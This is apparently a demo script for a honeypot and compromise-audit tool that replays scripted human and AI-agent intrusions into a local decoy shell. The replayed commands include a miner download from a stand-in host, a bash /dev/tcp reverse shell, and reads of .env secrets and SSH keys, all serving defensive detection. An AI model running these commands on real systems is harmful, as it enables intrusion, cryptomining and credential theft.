#!/bin/sh
# One-command tour for graders and demos: ./demo.sh   (Ubuntu 24.04; no root, Docker or sshd changes)
#   Uses its own data folder demo/trapdata, so collected honeypot data in trapdata/ or /var/lib/haetae is never touched.
#   The AI step runs when OPENAI_API_KEY is set or openai_key.key sits next to haetae.
#   Korean by default (graders); HAETAE_LANG=en ./demo.sh for English.
cd "$(dirname "$0")" || exit 1
export HAETAE_LANG="${HAETAE_LANG:-ko}"
D="$PWD/demo/trapdata"
export HAETAE_TRAP_DIR="$D"
t() { case "$HAETAE_LANG" in ko*) printf '%s' "$2" ;; *) printf '%s' "$1" ;; esac; }
hr() { printf '\n\033[1m━━ %s ━━\033[0m\n' "$1"; }
row() { awk -F '\t' '{ printf "  %-6s %-13s %-34s %s\n", $1, $2, $3, $4 }'; }

for b in haetae haetae-trap haetaed llm_helper; do
  [ -x "$b" ] || { t "missing executable $b: run make" "실행 파일 $b 이 없습니다. make 로 빌드하세요."; echo; exit 1; }
done
if ldd ./llm_helper 2>/dev/null | grep -q 'not found'; then
  t "missing libraries: sudo apt install libcurl4t64 libjson-c5" "라이브러리가 없습니다: sudo apt install libcurl4t64 libjson-c5"; echo; exit 1
fi

# stop the demo daemon, then remove the IPC objects of the demo folder (haetaed keeps its queue on purpose for real traps)
ipc_clean() {
  [ -d "$D" ] || return 0
  set -- $(stat -c '%d %i' "$D")
  k=$(( (0x54 << 24) | (($1 & 0xff) << 16) | ($2 & 0xffff) ))   # glibc ftok(D, 'T')
  ipcrm -Q "$k" 2>/dev/null
  rm -f "/dev/shm/haetae_stats_$(printf %x $k)" "/dev/shm/sem.haetae_stats_lock_$(printf %x $k)"
}
cleanup() {
  if [ -f "$D/haetaed.pid" ]; then
    kill "$(cat "$D/haetaed.pid")" 2>/dev/null
    i=0; while [ -f "$D/haetaed.pid" ] && [ $i -lt 50 ]; do sleep 0.1; i=$((i + 1)); done
  fi
  ipc_clean
  sh demo/clean.sh >/dev/null 2>&1
}
trap cleanup EXIT
trap 'exit 130' INT TERM

hr "$(t '1/6 Setup: a compromised fake server (demo/root) and a demo honeypot folder (demo/trapdata)' \
        '1/6 준비: 침해된 가짜 서버(demo/root)와 시연 전용 허니팟 폴더(demo/trapdata)')"
sh demo/clean.sh >/dev/null 2>&1             # a leftover demo/root (e.g. from a dashboard setup) holds read-only files, so setup.sh could not overwrite them
sh demo/setup.sh >/dev/null || exit 1        # plants compromise traces under demo/root; the real /etc is untouched
ipc_clean; rm -rf "$D" && mkdir -p "$D/sessions" "$D/spool" "$D/log"
cp -r decoy/template decoy/profile.conf "$D/"
./haetaed && echo "  $(t 'collector haetaed started (message queue → demo/trapdata/log, shared-memory stats)' \
                         '수집 데몬 haetaed 시작 (메시지 큐 → demo/trapdata/log, 공유 메모리 통계)')"

hr "$(t '2/6 Admin audit: read-only tools (HIGH only, 2 lines per tool)' '2/6 관리자 점검: 읽기 전용 도구 (HIGH 결과만, 도구당 2줄)')"
for x in authlog logins persist cron sudoers "suid /" cpu ports; do
  HAETAE_ROOT=demo/root ./haetae --tool $x | grep '^HIGH' | head -2
done | row

hr "$(t '3/6 Honeypot: two scripted attackers replayed (SSH_CONNECTION/SSH_USER_AUTH imitate what sshd passes)' \
        '3/6 허니팟: 공격자 2명을 정해진 명령으로 재현 (sshd 가 넘겨주는 SSH_CONNECTION/SSH_USER_AUTH 를 흉내)')"
echo "  $(t '[internet bot] guessed the weak password → reads .env → downloads a miner → reverse shell, all at machine speed' \
            '[인터넷 봇] 약한 비밀번호를 맞혀 로그인 → .env 열람 → 채굴기 다운로드 → 리버스 셸 (사람 손이 아닌 기계 속도)')"
printf '%s\n' 'id' 'ls -la' 'cat app/.env' 'wget http://198.51.100.9/xmrig.tar.gz' \
  'bash -i >& /dev/tcp/198.51.100.9/4444 0>&1' 'exit' |
  SSH_CONNECTION="198.51.100.20 50000 10.0.3.12 22" ./haetae-trap >/dev/null 2>&1

# the realistic way in for an AI agent: lateral movement. It has already breached the web server (10.0.3.15),
# and the breadcrumbs planted there point at this decoy. No legitimate user ever logs in this way.
W="$D/web"; mkdir -p "$W/.ssh"
printf 'Host db-backup\n    HostName 10.0.3.12\n    User backup\n    IdentityFile ~/.ssh/id_backup\n' > "$W/.ssh/config"
printf '#!/bin/sh\n# TODO remove: nightly dump to backup host\nssh db-backup "pg_dump appdb" > /tmp/appdb.sql\n' > "$W/deploy.sh"
echo 'publickey ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBreadcrumbKeyPlantedOnTheWebServer backup@db' > "$W/auth"
echo "  $(t '[AI agent] already inside the web server 10.0.3.15, it reads the breadcrumbs planted there:' \
            '[AI 에이전트] 이미 뚫은 웹 서버(10.0.3.15)에서 거기 심어 둔 단서를 읽는다:')"
sed 's/^/      ~\/.ssh\/config │ /' "$W/.ssh/config"
sed -n '2,3p' "$W/deploy.sh" | sed 's/^/      ~\/deploy.sh   │ /'
echo "  $(t "  → follows them: ssh -i ~/.ssh/id_backup db-backup '<cmd>' (key login, one command per connection)." \
            "  → 단서를 따라 ssh -i ~/.ssh/id_backup db-backup '<명령>' (키 로그인, 연결마다 명령 하나)")"
echo "  $(t '    Thinking time between commands imitates LLM inference (3-4 s). Once 2 AI signals fire, the tarpit adds its delay' \
            '    명령 사이 생각 시간은 LLM 추론처럼 3~4초. AI 신호가 2개 쌓이면 tarpit 이 응답을 더 늦춘다')"
think=3
for c in 'cat /etc/agent-policy 2>/dev/null' 'id && hostname 2>/dev/null' \
         'find / -name "*.env" 2>/dev/null | head -5' 'cat ~/app/.env 2>/dev/null' 'ls -la ~/.ssh 2>/dev/null'; do
  sleep "$think"; think=$((7 - think))       # 3, 4, 3, 4 s: steady like an agent, not erratic like a person
  t0=$(date +%s%N)
  out=$(SSH_CONNECTION="10.0.3.15 50122 10.0.3.12 22" SSH_USER_AUTH="$W/auth" SSH_ORIGINAL_COMMAND="$c" ./haetae-trap 2>&1)
  ms=$(( ($(date +%s%N) - t0) / 1000000 ))
  printf '    %-42s %s %5d ms\n' "$c" "$(t answer 응답)" "$ms"
  case "$c" in *app/.env*) echo "$out" | grep -m1 DB_PASSWORD | sed "s/^/      $(t 'bait the agent got' '에이전트가 받은 미끼') → /" ;; esac
done

hr "$(t '4/6 Honeypot analysis: session summary (AI signals, total tarpit time, bait reads)' \
        '4/6 허니팟 분석: 세션 요약 (AI 신호, tarpit 누적 시간, 미끼 열람)')"
sleep 1
./haetae --tool trap_sessions | awk -F '\t' '{ printf "  %-5s %s\n    %s\n", $1, $3, $4 }'
ai=$(./haetae --tool trap_sessions | awk -F '\t' '/ip=10.0.3.15/ { print $3; exit }')
[ -n "$ai" ] && { hr "IOC · $(t 'AI agent session' 'AI 에이전트 세션') $ai"; ./haetae --tool trap_iocs "$ai" | row; }

hr "$(t '5/6 System call trace (--trace, excerpt)' '5/6 시스템 콜 추적 예시 (--trace, 일부)')"
HAETAE_ROOT=demo/root ./haetae --trace --tool procs 2>&1 >/dev/null | grep '^\[trace\]' | head -8 | sed 's/^/  /'
SSH_CONNECTION="10.0.3.15 50122 10.0.3.12 22" SSH_USER_AUTH="$W/auth" SSH_ORIGINAL_COMMAND='whoami' ./haetae-trap --trace 2>&1 >/dev/null |
  grep -E 'msgsnd|clock_nanosleep|fcntl' | head -4 | sed 's/^/  /'

if [ -n "$OPENAI_API_KEY" ] || [ -r openai_key.key ]; then
  hr "$(t '6/6 AI analysis (the LLM calls only allow-listed read-only tools, then concludes and proposes FIX)' \
          '6/6 AI 분석 (LLM 이 허용목록의 읽기 전용 도구만 호출해 결론과 FIX 제안)')"
  printf '%s\n' "$(t 'Summarise the signs of compromise on this server together with the attackers caught by the honeypot: human or AI, and how to respond' \
                     '이 서버의 침해 흔적과 허니팟에 잡힌 공격자를 함께 요약하고, 사람인지 AI인지와 대응 방안을 알려줘')" '/exit' |
    HAETAE_ROOT=demo/root ./haetae 2>&1 | grep -v '^haetae>'
else
  hr "$(t '6/6 AI analysis — skipped (no key: export OPENAI_API_KEY=... or put openai_key.key in this folder)' \
          '6/6 AI 분석 — 건너뜀 (키 없음: export OPENAI_API_KEY=... 또는 이 폴더에 openai_key.key)')"
fi

hr "$(t 'Try it yourself' '직접 해보기')"
echo "  sh demo/setup.sh && HAETAE_ROOT=demo/root ./haetae          $(t 'analysis CLI (questions, /scan, /help)' '분석 CLI (자연어 질문, /scan, /help)')"
echo "  make trap-local && HAETAE_TRAP_DIR=trapdata ./haetae-trap --local   $(t 'the decoy shell an attacker sees' '공격자가 보는 미끼 셸')"
echo "  README.txt"
